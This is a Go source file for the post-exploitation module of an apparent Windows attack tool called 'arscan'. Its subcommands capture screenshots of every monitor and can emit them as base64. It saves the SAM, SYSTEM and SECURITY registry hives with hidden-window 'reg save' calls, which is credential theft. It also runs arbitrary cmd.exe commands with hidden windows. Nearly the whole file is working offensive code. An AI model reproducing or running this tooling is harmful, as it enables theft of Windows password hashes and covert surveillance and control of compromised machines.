package main

import (
	"bufio"
	"encoding/base64"
	"fmt"
	"image"
	"image/jpeg"
	"image/png"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/image/draw"
)

var (
	modGdi32      = syscall.NewLazyDLL("gdi32.dll")
	modUser32Post = syscall.NewLazyDLL("user32.dll")

	procGetDC                  = modUser32Post.NewProc("GetDC")
	procReleaseDC              = modUser32Post.NewProc("ReleaseDC")
	procCreateCompatibleDC     = modGdi32.NewProc("CreateCompatibleDC")
	procCreateCompatibleBitmap = modGdi32.NewProc("CreateCompatibleBitmap")
	procSelectObject           = modGdi32.NewProc("SelectObject")
	procBitBlt                 = modGdi32.NewProc("BitBlt")
	procGetDeviceCaps          = modGdi32.NewProc("GetDeviceCaps")
	procDeleteDC               = modGdi32.NewProc("DeleteDC")
	procDeleteObject           = modGdi32.NewProc("DeleteObject")
	procGetDIBits              = modGdi32.NewProc("GetDIBits")
	procEnumDisplayMonitors_   = modUser32Post.NewProc("EnumDisplayMonitors")
	procGetMonitorInfoW        = modUser32Post.NewProc("GetMonitorInfoW")
	procGetSystemMetrics       = modUser32Post.NewProc("GetSystemMetrics")
)

const (
	SRCCOPY            = 0x00CC0020
	CAPTUREBLT         = 0x40000000
	DESKTOPHORZRES     = 118
	DESKTOPVERTRES     = 117
	BI_RGB             = 0
	MONITORINFOF_PRIMARY = 1
	SM_XVIRTUALSCREEN  = 76
	SM_YVIRTUALSCREEN  = 77
	SM_CXVIRTUALSCREEN = 78
	SM_CYVIRTUALSCREEN = 79
)

type _RECT struct {
	Left, Top, Right, Bottom int32
}

type _MONITORINFO struct {
	CbSize    uint32
	RcMonitor _RECT
	RcWork    _RECT
	DwFlags   uint32
}

// BITMAPINFOHEADER for GetDIBits
type BITMAPINFOHEADER struct {
	Size          uint32
	Width         int32
	Height        int32
	Planes        uint16
	BitCount      uint16
	Compression   uint32
	SizeImage     uint32
	XPelsPerMeter int32
	YPelsPerMeter int32
	ClrUsed       uint32
	ClrImportant  uint32
}

// BMP file header for legacy BMP output
type BMPFile struct {
	BfType      uint16
	BfSize      uint32
	BfReserved1 uint16
	BfReserved2 uint16
	BfOffBits   uint32
}

type ScreenInfo struct {
	Index     int
	X, Y      int32
	Width, Height int32
	IsPrimary bool
}

// runPostEx dispatches post-exploitation commands
func runPostEx(args []string) {
	if len(args) == 0 {
		fmt.Println("Usage: arscan postex <screenshot|listScreens|samsave|exec> [args]")
		return
	}

	// Interactive mode
	if args[0] == "-i" || args[0] == "--interactive" {
		postExInteractive()
		return
	}

	sub := args[0]
	subArgs := args[1:]

	switch sub {
	case "screenshot", "screen":
		runScreenShot(subArgs)
	case "listScreens", "list-displays":
		listScreens()
	case "samsave", "sam":
		runExportSAM(subArgs)
	case "exec", "run":
		runExecuteCmd(subArgs)
	default:
		fmt.Printf("Unknown postex subcommand: %s\n", sub)
	}
}

// ========================================================================
// ScreenShot — multi-monitor, JPEG/PNG/BMP, scaling, interactive mode
// ========================================================================

func runScreenShot(args []string) {
	screenIdx := -2 // -2 = unset
	format := ""
	quality := 85
	scale := 100
	outputPath := ""
	outputBase64 := false
	listOnly := false
	interactive := false

	// Parse flags
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--screen":
			if i+1 < len(args) {
				v, err := strconv.Atoi(args[i+1])
				if err == nil {
					screenIdx = v
				}
				i++
			}
		case "--format":
			if i+1 < len(args) {
				format = strings.ToLower(args[i+1])
				i++
			}
		case "--quality":
			if i+1 < len(args) {
				v, err := strconv.Atoi(args[i+1])
				if err == nil {
					quality = clamp(v, 1, 100)
				}
				i++
			}
		case "--scale":
			if i+1 < len(args) {
				v, err := strconv.Atoi(args[i+1])
				if err == nil {
					scale = clamp(v, 10, 100)
				}
				i++
			}
		case "--output":
			if i+1 < len(args) {
				outputPath = args[i+1]
				i++
			}
		case "--base64":
			outputBase64 = true
		case "--list-screens":
			listOnly = true
		case "--interactive", "-i":
			interactive = true
		default:
			// treat as legacy positional output path
			outputPath = strings.Join(args[i:], " ")
		}
	}

	if listOnly {
		listScreens()
		return
	}

	// Validate format
	switch format {
	case "", "jpeg", "jpg", "png", "bmp":
	default:
		fmt.Printf("  [err] Unsupported format: %s (use: jpeg, png, bmp)\n", format)
		return
	}

	// Enter interactive mode if explicitly requested or no flags provided
	hasFlags := screenIdx != -2 || format != "" || outputBase64 || outputPath != "" || scale != 100 || quality != 85
	if interactive || !hasFlags {
		screenShotInteractive(&screenIdx, &format, &quality, &scale, &outputPath, &outputBase64)
	}

	// Auto-detect format from file extension if not explicitly set
	if format == "" && outputPath != "" {
		switch strings.ToLower(filepath.Ext(outputPath)) {
		case ".jpg", ".jpeg":
			format = "jpeg"
		case ".png":
			format = "png"
		case ".bmp":
			format = "bmp"
		}
	}

	if screenIdx == -2 {
		screenIdx = -1 // default to all screens
	}
	if format == "" {
		format = "jpeg"
	}

	// Capture
	img, err := captureScreen(screenIdx, scale)
	if err != nil {
		fmt.Printf("  [err] %v\n", err)
		return
	}

	// Determine save path
	if outputPath == "" && !outputBase64 {
		ext := format
		if ext == "jpg" {
			ext = "jpeg"
		}
		exe, _ := os.Executable()
		outputPath = filepath.Join(filepath.Dir(exe),
			fmt.Sprintf("screenshot_%s.%s", time.Now().Format("20060102_150405"), ext))
	}

	if outputBase64 {
		// Encode to base64 and print to stdout
		b64, err := encodeToBase64(img, format, quality)
		if err != nil {
			fmt.Printf("  [err] %v\n", err)
			return
		}
		fmt.Printf("--- Screenshot (base64) ---\n")
		fmt.Printf("  Format: %s | Scale: %d%% | Quality: %d\n", format, scale, quality)
		fmt.Printf("  Size: %dx%d\n", img.Bounds().Dx(), img.Bounds().Dy())
		fmt.Printf("  Data:\n%s\n", b64)
	} else {
		// Save to file
		size, err := saveToFile(img, outputPath, format, quality)
		if err != nil {
			fmt.Printf("  [err] %v\n", err)
			return
		}
		fmt.Printf("--- ScreenShot ---\n")
		fmt.Printf("  [+] Screenshot saved: %s (%d bytes)\n", outputPath, size)
		fmt.Printf("  Resolution: %dx%d | Format: %s | Scale: %d%%\n",
			img.Bounds().Dx(), img.Bounds().Dy(), format, scale)
	}
}

// screenShotInteractive presents an interactive menu for screenshot options
func screenShotInteractive(screenIdx *int, format *string, quality, scale *int, outputPath *string, outputBase64 *bool) {
	reader := bufio.NewReader(os.Stdin)

	fmt.Println()
	fmt.Println("=== Screenshot Interactive ===")
	fmt.Println()

	// Step 1: Select screen
	screens := enumScreens()
	fmt.Println("Available Screens:")
	fmt.Printf("  %-8s %-4s %-16s %s\n", "CLI Arg", "", "Resolution", "Position")
	fmt.Println("  " + strings.Repeat("-", 50))
	fmt.Printf("  %-8s %-4s %-16s %s\n", "-1", "", "All screens", "virtual desktop")
	fmt.Printf("  %-8s %-4s %-16s %s\n", "0", "", "(auto)", "primary monitor")
	for _, s := range screens {
		pri := ""
		if s.IsPrimary {
			pri = "*"
		}
		fmt.Printf("  %-8d %-4s %-4dx%-5d (%d, %d)\n",
			s.Index+1, pri, s.Width, s.Height, s.X, s.Y)
	}
	fmt.Print("\nSelect screen [-1=all, 0=primary, N=specific] (default: -1): ")
	input, _ := reader.ReadString('\n')
	input = strings.TrimSpace(input)
	if input != "" {
		if v, err := strconv.Atoi(input); err == nil {
			*screenIdx = v
		}
	} else {
		*screenIdx = -1
	}

	// Step 2: Format
	fmt.Println()
	fmt.Println("Output format:")
	fmt.Println("  [1] JPEG  (small size, configurable quality)")
	fmt.Println("  [2] PNG   (lossless, larger)")
	fmt.Println("  [3] BMP   (uncompressed, largest)")
	fmt.Printf("Select format (default: JPEG): ")
	input, _ = reader.ReadString('\n')
	input = strings.TrimSpace(input)
	switch input {
	case "2", "png":
		*format = "png"
	case "3", "bmp":
		*format = "bmp"
	default:
		*format = "jpeg"
	}

	// Step 3: Quality (JPEG only)
	if *format == "jpeg" || *format == "jpg" {
		fmt.Printf("\nJPEG quality 1-100 (default: 85): ")
		input, _ = reader.ReadString('\n')
		input = strings.TrimSpace(input)
		if input != "" {
			if v, err := strconv.Atoi(input); err == nil {
				*quality = clamp(v, 1, 100)
			}
		}
	}

	// Step 4: Scale
	fmt.Printf("\nScale %% 10-100 (default: 100): ")
	input, _ = reader.ReadString('\n')
	input = strings.TrimSpace(input)
	if input != "" {
		if v, err := strconv.Atoi(input); err == nil {
			*scale = clamp(v, 10, 100)
		}
	}

	// Step 5: Output mode
	fmt.Println()
	fmt.Println("Output:")
	fmt.Println("  [1] Save to file")
	fmt.Println("  [2] Base64 to stdout")
	fmt.Printf("Select output (default: file): ")
	input, _ = reader.ReadString('\n')
	input = strings.TrimSpace(input)
	if input == "2" || strings.ToLower(input) == "base64" {
		*outputBase64 = true
	} else {
		*outputBase64 = false
	}

	if !*outputBase64 {
		ext := *format
		if ext == "jpg" {
			ext = "jpeg"
		}
		defaultName := fmt.Sprintf("screenshot_%s.%s", time.Now().Format("20060102_150405"), ext)
		fmt.Printf("\nSave path (default: %s): ", defaultName)
		input, _ = reader.ReadString('\n')
		input = strings.TrimSpace(input)
		if input != "" {
			*outputPath = input
		} else {
			exe, _ := os.Executable()
			*outputPath = filepath.Join(filepath.Dir(exe), defaultName)
		}
	}

	fmt.Println()
}

// captureScreen captures the specified screen and returns an image.Image
// screenIndex: -1 = all screens, 0 = primary, 1+ = specific monitor (1-based)
func captureScreen(screenIndex, scalePercent int) (image.Image, error) {
	var x, y, w, h int32

	if screenIndex == -1 {
		// All screens: virtual desktop
		x = int32(getSystemMetrics(SM_XVIRTUALSCREEN))
		y = int32(getSystemMetrics(SM_YVIRTUALSCREEN))
		w = int32(getSystemMetrics(SM_CXVIRTUALSCREEN))
		h = int32(getSystemMetrics(SM_CYVIRTUALSCREEN))
	} else {
		screens := enumScreens()
		if len(screens) == 0 {
			return nil, fmt.Errorf("no monitors detected")
		}

		target := -1
		if screenIndex == 0 {
			// Find primary monitor
			for _, s := range screens {
				if s.IsPrimary {
					target = s.Index
					break
				}
			}
			if target == -1 {
				target = screens[0].Index
			}
		} else {
			target = screenIndex - 1 // user 1-based -> 0-based
			if screenIndex == 0 {
				target = 0
			}
		}

		if target < 0 || target >= len(screens) {
			return nil, fmt.Errorf("invalid screen index %d (available: 0-%d)", target, len(screens)-1)
		}

		s := screens[target]
		x = s.X
		y = s.Y
		w = s.Width
		h = s.Height
	}

	if w <= 0 || h <= 0 {
		return nil, fmt.Errorf("invalid capture dimensions: %dx%d", w, h)
	}

	// Get desktop DC
	hdc, _, _ := procGetDC.Call(0)
	if hdc == 0 {
		return nil, fmt.Errorf("GetDC failed")
	}
	defer procReleaseDC.Call(0, hdc)

	// Create compatible DC and bitmap
	memDC, _, _ := procCreateCompatibleDC.Call(hdc)
	if memDC == 0 {
		return nil, fmt.Errorf("CreateCompatibleDC failed")
	}
	defer procDeleteDC.Call(memDC)

	hbitmap, _, _ := procCreateCompatibleBitmap.Call(hdc, uintptr(w), uintptr(h))
	if hbitmap == 0 {
		return nil, fmt.Errorf("CreateCompatibleBitmap failed")
	}
	defer procDeleteObject.Call(hbitmap)

	// Select bitmap
	procSelectObject.Call(memDC, hbitmap)

	// BitBlt with CAPTUREBLT to capture layered windows
	ret, _, _ := procBitBlt.Call(memDC, 0, 0, uintptr(w), uintptr(h), hdc,
		uintptr(x), uintptr(y), SRCCOPY|CAPTUREBLT)
	if ret == 0 {
		return nil, fmt.Errorf("BitBlt failed (try running as administrator)")
	}

	// Prepare bitmap info for GetDIBits (32-bit BGRA)
	bi := BITMAPINFOHEADER{
		Size:        40,
		Width:       w,
		Height:      h,
		Planes:      1,
		BitCount:    32,
		Compression: BI_RGB,
	}
	bi.SizeImage = uint32(w) * uint32(h) * 4

	pixelData := make([]byte, bi.SizeImage)
	ret, _, _ = procGetDIBits.Call(hdc, hbitmap, 0, uintptr(h),
		uintptr(unsafe.Pointer(&pixelData[0])),
		uintptr(unsafe.Pointer(&bi)),
		0)
	if ret == 0 {
		return nil, fmt.Errorf("GetDIBits failed (try running as administrator)")
	}

	// Convert BGRA raw data to image.RGBA
	img := image.NewRGBA(image.Rect(0, 0, int(w), int(h)))
	stride := int(w) * 4
	for row := 0; row < int(h); row++ {
		// DIB is bottom-up, flip it
		srcRow := (int(h) - 1 - row) * stride
		dstOff := row * img.Stride
		for col := 0; col < int(w); col++ {
			srcOff := srcRow + col*4
			// BGRA -> RGBA
			img.Pix[dstOff+0] = pixelData[srcOff+2] // R
			img.Pix[dstOff+1] = pixelData[srcOff+1] // G
			img.Pix[dstOff+2] = pixelData[srcOff+0] // B
			img.Pix[dstOff+3] = pixelData[srcOff+3] // A
			dstOff += 4
		}
	}

	// Optional scaling
	if scalePercent > 0 && scalePercent < 100 {
		scaledW := int(w) * scalePercent / 100
		scaledH := int(h) * scalePercent / 100
		if scaledW < 1 {
			scaledW = 1
		}
		if scaledH < 1 {
			scaledH = 1
		}
		dst := image.NewRGBA(image.Rect(0, 0, scaledW, scaledH))
		draw.ApproxBiLinear.Scale(dst, dst.Bounds(), img, img.Bounds(), draw.Over, nil)
		img = dst
	}

	return img, nil
}

// saveToFile encodes the image and writes to a file. Returns file size.
func saveToFile(img image.Image, path, format string, quality int) (int, error) {
	f, err := os.Create(path)
	if err != nil {
		return 0, fmt.Errorf("create file: %w", err)
	}
	defer f.Close()

	switch format {
	case "jpeg", "jpg":
		err = jpeg.Encode(f, img, &jpeg.Options{Quality: quality})
	case "png":
		err = png.Encode(f, img)
	case "bmp":
		err = encodeBMP(f, img)
	default:
		err = fmt.Errorf("unsupported format: %s", format)
	}

	if err != nil {
		return 0, err
	}

	info, _ := f.Stat()
	return int(info.Size()), nil
}

// encodeToBase64 encodes the image to a base64 string
func encodeToBase64(img image.Image, format string, quality int) (string, error) {
	var buf strings.Builder

	switch format {
	case "jpeg", "jpg":
		err := jpeg.Encode(&buf, img, &jpeg.Options{Quality: quality})
		if err != nil {
			return "", fmt.Errorf("jpeg encode: %w", err)
		}
	case "png":
		err := png.Encode(&buf, img)
		if err != nil {
			return "", fmt.Errorf("png encode: %w", err)
		}
	case "bmp":
		data, err := encodeBMPData(img)
		if err != nil {
			return "", fmt.Errorf("bmp encode: %w", err)
		}
		buf.Write(data)
	default:
		return "", fmt.Errorf("unsupported format: %s", format)
	}

	return base64.StdEncoding.EncodeToString([]byte(buf.String())), nil
}

// encodeBMP writes a BMP file from an image.Image
func encodeBMP(w *os.File, img image.Image) error {
	// Delegate to the shared BMP encoder
	data, err := encodeBMPData(img)
	if err != nil {
		return err
	}
	_, err = w.Write(data)
	return err
}

// encodeBMPData produces BMP bytes from an image.Image
func encodeBMPData(img image.Image) ([]byte, error) {
	bounds := img.Bounds()
	width := bounds.Dx()
	height := bounds.Dy()

	rowSize := (width*3 + 3) & ^3
	pixelOffset := uint32(14 + 40)
	bmpSize := pixelOffset + uint32(rowSize*height)

	// BMP file header
	bmpBuf := make([]byte, 0, bmpSize)
	bmpBuf = append(bmpBuf, 'B', 'M')
	bmpBuf = appendLittleEndian32(bmpBuf, bmpSize)
	bmpBuf = appendLittleEndian32(bmpBuf, 0) // reserved
	bmpBuf = appendLittleEndian32(bmpBuf, pixelOffset)

	// DIB header
	bmpBuf = appendLittleEndian32(bmpBuf, 40) // header size
	bmpBuf = appendLittleEndian32(bmpBuf, uint32(width))
	bmpBuf = appendLittleEndian32(bmpBuf, uint32(height))
	bmpBuf = appendLittleEndian16(bmpBuf, 1)  // planes
	bmpBuf = appendLittleEndian16(bmpBuf, 24) // bit count
	bmpBuf = appendLittleEndian32(bmpBuf, 0)  // compression (BI_RGB)
	bmpBuf = appendLittleEndian32(bmpBuf, 0)  // size image (0 for BI_RGB)
	bmpBuf = appendLittleEndian32(bmpBuf, 0)  // XPelsPerMeter
	bmpBuf = appendLittleEndian32(bmpBuf, 0)  // YPelsPerMeter
	bmpBuf = appendLittleEndian32(bmpBuf, 0)  // ClrUsed
	bmpBuf = appendLittleEndian32(bmpBuf, 0)  // ClrImportant

	// Pixel data (BGR, bottom-up rows with padding)
	rowPad := make([]byte, rowSize-width*3)
	for y := height - 1; y >= 0; y-- {
		for x := 0; x < width; x++ {
			r, g, b, _ := img.At(x, y).RGBA()
			bmpBuf = append(bmpBuf, byte(b>>8), byte(g>>8), byte(r>>8))
		}
		bmpBuf = append(bmpBuf, rowPad...)
	}

	return bmpBuf, nil
}

// ========================================================================
// Screen enumeration
// ========================================================================

// listScreens enumerates all monitors and prints their info
func listScreens() {
	screens := enumScreens()
	if len(screens) == 0 {
		fmt.Println("No monitors detected.")
		return
	}

	fmt.Println("=== Available Screens ===")
	fmt.Printf("  %-6s %-4s %-10s %-14s %s\n", "CLI Arg", "", "Resolution", "Position", "Flags")
	fmt.Println("  " + strings.Repeat("-", 52))
	fmt.Printf("  %-6s %-4s %-10s %-14s %s\n", "-1", "", "virtual", "desktop", "all screens")
	fmt.Printf("  %-6s %-4s %-10s %-14s %s\n", "0", "", "(auto)", "", "primary monitor")
	for _, s := range screens {
		pri := ""
		if s.IsPrimary {
			pri = "*"
		}
		flags := ""
		if s.IsPrimary {
			flags = "primary"
		}
		fmt.Printf("  %-6d %-4s %-4dx%-5d (%d, %d)   %s\n",
			s.Index+1, pri, s.Width, s.Height, s.X, s.Y, flags)
	}
	fmt.Println()
	fmt.Println("  Usage examples:")
	fmt.Println("    --screen -1    All screens (default)")
	fmt.Println("    --screen 0     Primary monitor")
	fmt.Println("    --screen 1     First monitor in list")
	fmt.Println("    --screen 2     Second monitor in list")
}

func enumScreens() []ScreenInfo {
	var screens []ScreenInfo

	cb := syscall.NewCallback(func(hMonitor uintptr, hdcMonitor uintptr, lprcMonitor uintptr, dwData uintptr) uintptr {
		rect := (*_RECT)(unsafe.Pointer(lprcMonitor))
		info := ScreenInfo{
			Index:   len(screens),
			X:       rect.Left,
			Y:       rect.Top,
			Width:   rect.Right - rect.Left,
			Height:  rect.Bottom - rect.Top,
		}

		// Check if primary via GetMonitorInfoW
		var mi _MONITORINFO
		mi.CbSize = uint32(unsafe.Sizeof(mi))
		ret, _, _ := procGetMonitorInfoW.Call(hMonitor, uintptr(unsafe.Pointer(&mi)))
		if ret != 0 {
			info.IsPrimary = (mi.DwFlags & MONITORINFOF_PRIMARY) != 0
		}

		screens = append(screens, info)
		return 1 // TRUE
	})

	procEnumDisplayMonitors_.Call(0, 0, cb, 0)

	return screens
}

func getSystemMetrics(index int) int {
	ret, _, _ := procGetSystemMetrics.Call(uintptr(index))
	return int(ret)
}

func clamp(v, min, max int) int {
	if v < min {
		return min
	}
	if v > max {
		return max
	}
	return v
}

// ========================================================================
// Legacy BMP helpers (used by encodeBMP)
// ========================================================================

func appendLittleEndian32(buf []byte, v uint32) []byte {
	return append(buf, byte(v), byte(v>>8), byte(v>>16), byte(v>>24))
}

func appendLittleEndian16(buf []byte, v uint16) []byte {
	return append(buf, byte(v), byte(v>>8))
}

// ========================================================================
// ExportSAM — save SAM/SYSTEM registry hives
// ========================================================================

func runExportSAM(args []string) {
	fmt.Println("--- Export SAM Hive ---")

	outputDir := ""
	if len(args) > 0 {
		outputDir = args[0]
	}
	if outputDir == "" {
		exe, _ := os.Executable()
		outputDir = filepath.Dir(exe)
	}

	// Use reg.exe save to export SAM and SYSTEM hives
	// Requires administrator/ SYSTEM privileges
	hives := []struct {
		Key  string
		File string
	}{
		{"HKLM\\SAM", "SAM.hive"},
		{"HKLM\\SYSTEM", "SYSTEM.hive"},
		{"HKLM\\SECURITY", "SECURITY.hive"},
	}

	saved := 0
	for _, h := range hives {
		path := filepath.Join(outputDir, h.File)
		cmd := exec.Command("reg", "save", h.Key, path, "/y")
		cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
		if output, err := cmd.CombinedOutput(); err != nil {
			fmt.Printf("  [-] Failed to save %s: %v\n", h.Key, err)
			if len(output) > 0 {
				fmt.Printf("     output: %s\n", strings.TrimSpace(string(output)))
			}
		} else {
			fmt.Printf("  [+] Saved: %s (%s)\n", h.File, path)
			saved++
		}
	}

	if saved == 0 {
		fmt.Println("  [!] Failed to export any hives. Administrator privileges required.")
	} else {
		fmt.Printf("  [+] Successfully exported %d hives\n", saved)
	}
}

// ========================================================================
// ExecuteCmd — run arbitrary shell commands
// ========================================================================

func runExecuteCmd(args []string) {
	if len(args) == 0 {
		fmt.Println("Usage: arscan postex exec <command>")
		return
	}

	cmdLine := strings.Join(args, " ")
	fmt.Printf("--- Execute Command ---\n")
	fmt.Printf("  CMD: %s\n", cmdLine)

	cmd := exec.Command("cmd", "/c", cmdLine)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	output, err := cmd.CombinedOutput()
	if err != nil {
		fmt.Printf("  [err] %v\n", err)
	}
	if len(output) > 0 {
		decoded := decodeACP(output)
		fmt.Printf("\n%s\n", string(decoded))
	}
	fmt.Printf("  [+] Exit code: %d\n", cmd.ProcessState.ExitCode())
}

func postExInteractive() {
	reader := newReader()
	for {
		fmt.Println()
		fmt.Println("=== Post-Exploitation Menu ===")
		fmt.Println()
		fmt.Println("  1. Screenshot              Interactive screenshot capture")
		fmt.Println("  2. List Screens            List available monitors")
		fmt.Println("  3. Export SAM Hives        SAM/SYSTEM/SECURITY (admin req.)")
		fmt.Println("  4. Execute Command         Run cmd.exe command")
		fmt.Println()
		fmt.Print("  Select (1-4, or 'q' to quit): ")

		line, _ := reader.ReadString('\n')
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		lower := strings.ToLower(line)
		if lower == "q" || lower == "quit" || lower == "exit" || lower == "back" {
			break
		}

		num, err := strconv.Atoi(line)
		if err != nil || num < 1 || num > 4 {
			fmt.Println("  Invalid selection.")
			continue
		}

		fmt.Println()
		switch num {
		case 1:
			runScreenShot(nil)
		case 2:
			listScreens()
		case 3:
			runExportSAM(nil)
		case 4:
			fmt.Print("  Command to execute: ")
			cmdLine, _ := reader.ReadString('\n')
			cmdLine = strings.TrimSpace(cmdLine)
			if cmdLine != "" {
				runExecuteCmd(strings.Fields(cmdLine))
			}
		}
	}
}
